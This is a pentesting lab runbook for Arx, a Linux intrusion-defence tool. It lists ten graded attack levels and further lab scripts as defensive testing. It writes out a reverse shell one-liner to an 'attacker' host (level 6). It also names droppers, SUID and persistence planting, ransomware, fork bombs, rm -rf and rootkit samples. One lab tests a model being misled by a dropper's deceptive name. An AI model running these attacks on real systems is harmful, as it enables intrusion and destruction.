# Arx pentesting lab: levels 1 to 10

**Purpose:** to test Arx for real. Attack an isolated environment that Arx defends, from the most
trivial attempt up to trying to destroy it, and measure exactly what it detects, what it contains
and what gets past it. Gaps found here become roadmap work; nothing gets dressed up.

**Rules of engagement:** only against the lab environment (isolated network, no internet access in
the Docker mini-lab; host-only VLAN in the VM). Clean snapshot before each destructive level. Lab
tools are never used against third parties.

---

## Environments

### A. Docker mini-lab (fast; levels 1–6 and regressions)

Two containers on an internal network with no way out:

```bash
docker network create --internal arx-lab
# Victim: privileged Ubuntu 22.04 + Arx installed (deb or source), sealed baseline
# Attacker: kalilinux/kali-rolling with nmap/hydra/netcat
```

Honest limits: no full systemd or auditd, so Arx's sensors degrade to the base collectors (/proc,
ports, integrity, canaries). It's good for fast iteration, not as a final verdict.

### B. Real VM (levels 7–10 and final validation)

- Ubuntu 22.04 VM in UTM/Parallels/VMware (Mac) or VirtualBox, host-only network.
- **"Gold" snapshot:** Arx installed, `setup` done, baseline learned and sealed, canaries planted,
  `arx service install --enforce` active.
- Attacker: another VM (Kali) on the same host-only network.
- Restore the gold snapshot between levels. Level 10 IS EXPECTED to destroy the VM.

### C. Cloud range (future)

A pair of disposable VPSs for real outbound attacker traffic (TOR, a public lab C2). Only once A
and B are green.

---

## The 10 levels

| Level | Attack (procedure) | Expected Arx behavior | Passes if… |
|---|---|---|---|
| **1. Reconnaissance** | `nmap -sS` from the attacker | nft kernel trail (`inet arx scan4/6`: every incoming SYN, even to closed ports) → ≥8 ports/10 min → **Tier 1: new connections from that IP dropped** (a scan is only SYNs, which anyone can forge: replies and open connections are never cut) | `port_scan` finding + element in `scan_block4` (never `block_ipv4`) + attacker can't reach it (curl times out). Without nftables it degrades to procfs (only ports that accept) |
| **2. Brute force** | 8 real failed SSH attempts (sshpass) | Incremental auth.log → ≥6 failures/10 min from one IP → **Tier 1: IP block** | `auth_bruteforce` finding + IP blocked |
| **3. Weak credential** | SSH login with a new user or default credential | `login_users` outside the baseline → high finding | New finding logged and alerted |
| **4. Service exploitation** | Vulnerable web app planted (RCE) → the attacker opens a new listener (e.g. 4444) | New port → Tier 1: REAL firewall block + log | Block rule visible (ufw/nft) and it auto-expires |
| **5. Dropper** | Download "malware" to `/tmp`, `chmod +x`, run it | New executable in a suspect directory (high) → immediate **SIGSTOP** | Process in state T; SIGCONT on expiry; reappearance → Tier 2 |
| **6. Reverse shell** | `bash -i >& /dev/tcp/attacker/4444` from the victim; the attacker sends commands over the channel | Connection→process correlation (socket inode → `/proc/<pid>/exe`): a shell with an outbound socket → **Tier 1: channel blocked with DROP in nftables + SIGSTOP of the owning process only** | The earlier command runs; after detection, another command does NOT arrive even if the shell is unfrozen, and it can't reconnect; another host `bash` stays intact; on expiry, the held command DOES arrive (truly reversible). Since 0.1.0 any interpreter (Python, Perl, PHP…) is caught by behavior: see the network and CI labs |
| **7. Escalation** | Plant a new SUID binary (`chmod u+s`) | SUID sweep + integrity → **crit** | Crit finding on the next SUID sweep |
| **8. Persistence** | Entry in cron/systemd/`authorized_keys` | Integrity drift → **crit → Tier 2** (human decides) → restore from the vault + intruder quarantined | Pending item authorized → hostile file out of place and preserved as evidence |
| **9. Anti-forensics** | Truncate logs + read sensitive files (canaries) | Canary: read detected (high, one-shot); **auth.log truncation → `log_tamper`** | Canary ✓ + `log_tamper` finding (same inode, smaller size) |
| **10. Total destruction** | Simulated ransomware (mass encryption in a decoy tree) + fork bomb + `rm -rf` over canaries; in a VM | **The safety brake trips** past its hourly limits (per class, per origin, 40 in all), escalates everything to a human, mass critical alert | Breaker tripped + alerts sent + nothing irreversible done by Arx; the VM may die, which is why it's a VM |

**Level passed when:** the expected behavior happens AND evidence is left in `incidents.jsonl` /
`arx status`. A level with a GAP isn't a lab failure: it's the honest map of what's left to build
(and each gap already has a roadmap phase).

---

## The other labs

| Lab | What it adds | Command |
|---|---|---|
| **systemd** | Real `.deb`, `arx setup` through the console, the unit and its hardening, journald, `kill -9`, reboot and nftables `flush`, `ufw` with existing `allow` rules, the model from the service (its answer is simulated), control from the chat with a fake Telegram | `bash lab/systemd-lab.sh` |
| **Normal day** | No attacks: apt, services, logrotate, tmux, useradd, an in-house app, scp, all with `--enforce`. It measures whether Arx gets in the way and how much noise it makes. It's synthetic: a first number, not the metric | `bash lab/normal-day.sh` |
| **Level 10** | Encrypted canaries, a storm against the brake, a bounded fork bomb, log wiping, `kill -9`. What's measured: it stays up, alerts and does nothing irreversible | `bash lab/level10.sh` |
| **VM (Lima)** | Proof of origin, confinement and behavior watching on a real kernel, measured from a second VM: nginx from apt stays reachable; a stray `.deb` or an unowned unit gets its port blocked; a program of unproven origin keeps serving but can't reach the attacker, across a service restart and a real reboot; a watched service that starts talking somewhere new gets that connection cut; accepting gives the network back. Ubuntu 24.04, 22.04, or an unprivileged LXC container | `bash lab/lima-lab.sh` · `ARX_LIMA_VICTIM=arx-u22` · `ARX_LIMA_LXC=c1` |
| **Process watching (Lima)** | A fake web server starting a shell as `www-data` gets it frozen; a service starting a program it never started gets that process isolated without network; dozens of real SSH logins raise no sshd alarm | `bash lab/exec-lab.sh` |
| **Ephemeral exec identity (Lima)** | An independent netlink subscriber confirms 100 immediate execs and Arx must attribute 100/100 with zero overflow or drops; tmpfs, deleted binaries, script re-exec, blocked-reader watchdog and watcher kill release are measured separately | `bash lab/ephemeral-exec-lab.sh` · `ARX_LIMA_VICTIM=arx-deb13` |
| **sshd configuration (Lima)** | An AuthorizedKeysCommand script inside a `Match Group` block, just added: sshd runs it before authenticating on every login, and Arx freezes none; nor with `sshd -T` broken | `bash lab/sshd-config-lab.sh` |
| **Untrusted OpenSSH update (Lima)** | sshd loses outbound network but keeps DNS; an open session survives, new logins work, also after restarting sshd; accepting gives it all back | `bash lab/ssh-update-lab.sh` |
| **Uninstall (Lima)** | Stopping Arx or editing its unit is reported; `apt purge arx` leaves no drop-in, pin, unit, nftables table, config or state, and what was confined gets its network back | `bash lab/uninstall-lab.sh` |
| **Maintenance memory (Lima)** | Real APT/dpkg helpers start in a sibling slice; large-package streaming, serialization, timeout cleanup and fail-closed behavior are checked. A controlled 640 MiB helper is OOM-killed without killing Arx | `ARX_LIMA_VICTIM=arx-deb13 bash lab/maintenance-lab.sh` |
| **xz pattern (Lima)** | A real library injected into sshd runs a command before authentication: frozen within milliseconds before it can act, also a fork loop, and an outside SIGCONT can't wake it. Ubuntu 24.04 and Debian 13 (OpenSSH 10) | `bash lab/xz-lab.sh` |
| **DNS per service (Lima)** | A service learns its domains; a new one is reported, a machine-generated-looking one is high | `bash lab/dns-lab.sh` |
| **Libraries and secrets (Lima)** | A library in `/dev/shm` loaded into a service, or a service opening `/etc/shadow`: alert and no outbound network; a library from a package and a user reading shadow don't count | `bash lab/files-lab.sh` |
| **Supply chain (Lima)** | Signed updates from a vendor's own signed repository: one whose install script plants an SSH key, one whose unit calls home, and one of a library a service loads (the shape of the xz backdoor). Each service is confined or has the call cut, keeps serving, and is reported; accepting a version frees it | `bash lab/supply-chain-lab.sh` |

### Labs added in 0.1.0

Each one installs the package built from this tree in real VMs (Lima, Apple Virtualization) or in the CI runner, runs
real attacks against the real service in `--enforce`, and prints PASS/FAIL per check. VMs: Ubuntu 24.04
(`arx-victim`), Debian 13 (`arx-deb13`), Rocky Linux 9 with SELinux enforcing (`arx-rocky9`) and an attacker
(`arx-attacker`).

| Lab | What it proves | Command |
|---|---|---|
| **Containers** (CI) | Docker and Podman on the host: normal container life raises nothing; a program that wasn't in the image is drift; from a tmpfs or with a miner's name it is critical and the container is frozen; a reverse shell inside a bridged container is cut in `FORWARD` | `bash lab/containers-lab.sh` |
| **Execution** | Launched by a service: a memory-only program (memfd) is critical and suspended; one that deletes its own file is high and suspended; `ptrace` on another process suspends the tracer, not the victim; miners by name and by command line are suspended, sustained CPU alone is not; `bash /var/tmp/x.sh` run by a service is frozen at once with a copy of the script, and not alerted from a session; `arx undo` gives it all back | `bash lab/execution-lab.sh` |
| **Network** | A service exfiltrating 5 MB/s is limited in the kernel to about 1 MB/s after two 5-minute windows and keeps serving; `arx undo` restores its rate. A reverse shell opened by an interpreter that was already running, with no exec, is seen in about a second | `bash lab/network-lab.sh` |
| **Ransomware** | Mass encryption of `/srv` is frozen within about 2 seconds (249 of 300 files intact); `gzip -r` and copying documents raise nothing | `bash lab/ransomware-lab.sh` |
| **Gate** | fanotify permission only on writable places: observe, then prevent (EACCES for a service running from `/dev/shm` or `/tmp`), allow, immutable images, fail open when the gate is killed or frozen, 20 boots without a hang | `bash lab/gate-lab.sh` |
| **Gate restarts with self-protection** | 20 restarts of arx-gate under `arx protect on` while `sudo` and `cat /etc/shadow` keep opening files the gate holds, and 5 off→on cycles (the guard restarts first and reads /etc/shadow just as the gate leaves): none hangs, the gate comes back every time, never runs `sudo` and learns who administers from the guard. The kernel order it relies on, checked against this tree's `Gate.open`: `sudo python3 lab/fanotify-order.py` | `bash lab/gate-restart-lab.sh` · `ARX_LIMA_VICTIM=cobk-d13` |
| **Gate upgrade from 0.1.1.1** | The v0.1.1.1 release package (checked against its SHA256SUMS), guarded, gate observing, canaries and self-protection, upgraded to this tree's package while `sudo` and `cat /etc/shadow` keep opening files the old gate holds, several rounds: the preinst stops the old gate with `packaging/gate-rescue.py` (answers for it through a copy of its permission group, or, if self-protection forbids that, kills only whoever keeps it stuck and logs who), dpkg finishes, nothing is left waiting and the new guard and gate run | `bash lab/gate-upgrade-lab.sh` · `ARX_LIMA_VICTIM=cobk-d13` |
| **eBPF-LSM** | The experimental backend denies in the kernel (EPERM) on Debian 13 (6.12) and Rocky 9 (5.14); memfd and `/usr/bin` stay free; with the gate dead, everything runs; on Ubuntu without `lsm=…,bpf` it stays off and says why | `bash lab/bpflsm-lab.sh` |
| **Witness** | Pairing with a one-time code and a pinned certificate; signed beats and the incident log as written; a stop without notice, a SIGSTOP'd guard and a broken log chain each raise the alarm on the witness | `bash lab/witness-lab.sh` |
| **AI operator** (CI) | With a local fake model: a dropper whose name says "benign, release" and a model that obeys get nothing loosened; undoing is remembered; 1,000 low findings don't delay a critical one; spend is counted | `bash lab/ai-lab.sh` |
| **Exports and buttons** | rsyslog over UDP, TCP and TLS, a signed HTTPS webhook, SMTP with TLS, a fake Telegram with buttons, node_exporter; a receiver restart loses nothing | `bash lab/export-lab.sh` |
| **Console** | One Lima VM (Debian 13): a server governed by accounts, the console as its own user, nginx with TLS in front and a fake Telegram; never the code alone (console key + code through the tunnel and through nginx, a passkey enrolled with a one-time code), 421 with a hint without X-Forwarded-Proto, the global brake after 100 failures from outside (the tunnel still gets in), a proxy that sends `Host: 127.0.0.1` flagged, and the confirmations: block without a code, undo as a request confirmed on the server, a Telegram request confirmed in the console with its account's code | `bash lab/console-lab.sh` |
| **TOTP secrets** | One Lima VM with the bpf LSM (Debian 13): the accounts' authenticator keys move from `secrets.json` to the gate's file, the kernel refuses root opening it (a critical alert), codes keep working, and a new subadmin's key goes through `secrets.json` only until the gate takes it; the guard is pinned in bpffs and outlives the gate, the guardian hands it to a returning gate in seconds, a package upgrade leaves it vacant for the new gate, and killing both locks it until a reboot | `bash lab/totp-gate-lab.sh` |
| **Going back to 0.1.1.1** | One Lima VM with the bpf LSM: this tree as 0.1.2rc90 with the secrets held by the gate; the account's downgrade permit puts them back into `secrets.json` (0600) and the guardian leaves them there; a real `apt install` of the published 0.1.1.1 package; the gate's file and its pinned guard are gone and the account's code works in 0.1.1.1 | `bash lab/totp-downgrade-lab.sh` |
| **RPM** | Rocky 9 with SELinux enforcing: the `.rpm` built and installed with dnf, no false positives from dnf, `setenforce 0` and `gpgcheck=0` reported, the vault restores with the right label, auditd with `-e 2`, no AVC from Arx | `ARX_LIMA_VM=arx-rocky9 bash lab/rpm-lab.sh` |
| **Signed repositories** | APT and dnf repositories built and signed; a tampered `InRelease` or `repomd.xml` is rejected by its signature | `bash lab/repo-lab.sh` |
| **ATT&CK** | Atomic Red Team's Linux tests at a pinned commit, as a compromised service and as an administrator; the table is [docs/attack-coverage.md](../docs/attack-coverage.md) | `ARX_LIMA_VM=arx-deb13 bash lab/attack-lab.sh` |
| **Rootkits** (lab servers only: it loads hostile code into the kernel and reboots at the end) | Real samples against the cross-view, each seen through at least two independent channels: libprocesshider (`LD_PRELOAD`), Diamorphine (a module that leaves the list; the system call table read from `/proc/kcore` names the calls it replaced), bad-bpf (`bpf_probe_write_user`) and Singularity (kernels 6.x: hides from the module lists, taint, `cgroup.procs`, sock_diag and ftrace's list, and blocks `/proc/kcore`; caught by the process the kernel announced, the test bind on its port, the files read from the disk and kcore going away) | `ARX_HOST="-F cfg server" bash lab/rootkit-lab.sh singularity` |
| **Intrusion from inside** | An account guessed through SSH from the server's own private address (what the decoy's bot did to `backup`): the brute force is pinned on the process that runs it, the guessed account is locked | `bash lab/inside-brute-lab.sh` |

They use their own image, `lab/systemd/Dockerfile`, built only from the official `ubuntu:22.04` and
Ubuntu packages. With systemd as PID 1 in a privileged container, they share a kernel with Docker:
no auditd and no real kernel reboot. A real kernel and a real reboot are in the Lima lab; the level 7–10 runbook in `lab/vm/` still hasn't been run.

## Running

```bash
lab/docker-lab.sh        # TWO-container mini-lab: real L1, L2 and L6 (nmap/sshpass/
                         # reverse shell from the attacker) + L4,5,7,8,9 on the victim +
                         # containment check + tarpit phase (throttles instead of blocking)
lab/demo.sh              # short version with three attacks and Arx's real output (the README GIF)
```

The scoreboard prints PASS/FAIL per level. Levels 3 and 10 run in containers (L3 with a real sshd
here and in the systemd lab; L10 in `lab/level10.sh`); the VM in `lab/vm/` is still pending. Level 6
is validated in the network phase: the attacker listens with `nc`, the victim opens the classic
reverse shell, and Arx cuts the channel and suspends only the owner. Since 0.1.0 the same holds for any
interpreter: a shell's standard input and output on an outbound socket is the signal, not the program's name.

**Tarpit (Core)** is validated in its own phase: with the `ip_response=tarpit` policy, Arx puts the
scanner's IP in the scan set `scan_block4` (not `block_ipv4`): since 0.1.2 a scan, made of forgeable SYN packets,
cuts new connections only to ports that are not public, so a real visitor whose address was forged keeps reaching
the site. The effect is measured from the attacker: `nmap` must stop seeing the open (not public) ports. It only applies to scans: against SSH brute force it barely slows anything (from
56 to 34 passwords in 20 s), so that keeps being blocked. It isn't a classic connection-holding tarpit.

**Trap files (`hostile`):** the guard loop reads data the attacker controls. A dropper with a hostile
tail, a FIFO on its path, a dropper that deletes itself and names with non-UTF-8 bytes or newlines
must not hang or crash Arx, and the dropper must end up suspended.

**Identity (`identity`):** the account lock is tested against a real `sshd`. Sessions with and
without a terminal, a detached process and a root born from the session must die; the key and the
password must stop working, stay that way a month later and come back with `arx unlock`; and an
account the admin had already locked must stay locked. `identity-llm` does the same with the model's
verdict on a real login from the attacker (only its answer is simulated), and `identity-forged`
checks that a fake line in auth.log locks nobody.

**FORWARD:** a service published through DNAT, the way Docker does it. A blocked IP must not reach it.

**Proposals:** closing SSH passwords against a real `sshd`, measured from the attacker, with the key
still getting in, and undoing it.

**Vaccines (F17):** the channel is served from the attacker's container, to make it clear that the
signature is what counts: anything altered or signed with another key is discarded unopened. Two
hosts validate the same package on their own, and a rule that matches a binary on only one of them
is rejected only there.

Two harness lessons: `ncat` with closed stdin (`docker exec -d`) closes each connection at once,
which is why the C2 uses `nc`; and `ss -K` validates nothing on Docker Desktop, because its kernel
doesn't have `CONFIG_INET_DIAG_DESTROY` and the command returns 0 without cutting anything.

## 0.1.2 limits: a user's FUSE that never answers (`lim-varios/fuse_lab.py`)

`sudo python3 lab/lim-varios/fuse_lab.py <repo>` on a throwaway VM with `/dev/fuse` (it only touches a temporary
directory of its own). A minimal FUSE daemon written in the lab itself (the kernel protocol, no libfuse) answers INIT
and then never answers anything, mounted the way a user with `user_allow_other` would (user_id=1000, allow_other).
It shows that a `stat` inside hangs and that not even SIGKILL frees it once the daemon read the request; that safepath,
procid, the static analysis and a `/proc/self/fd/N` magic link refuse it at once; that fusefence sees it; and that
hangguard spots a thread stuck on it, aborts that connection through fusectl and the thread comes back with ENOTCONN.
Expected: `── 16 pasan, 0 fallan` (Debian 13, kernel 6.12).

## 0.1.2 limits: moving without copying what does not fit in the vault (`lim-varios/vault_lab.py`)

`sudo python3 lab/lim-varios/vault_lab.py <repo>` on a throwaway VM with `btrfs-progs` and Linux ≥ 5.18. With the
per-file limit at 1 MiB and 2-3 MiB of random data owned by an account, it checks the four ways out: a tmpfs (into
`<mount>/.arx-quarantine`), a Btrfs bind mount (EXDEV, then FICLONE, free space unchanged), the vault's own mount (a
rename) and what cannot move (a read-only filesystem keeps its hash; a read-only bind of the same Btrfs keeps a free
reflink copy; a mount root anyone writes is not used and the file is neutralized in place). Expected:
`── 11 pasan, 0 fallan` (Debian 13, kernel 6.12).
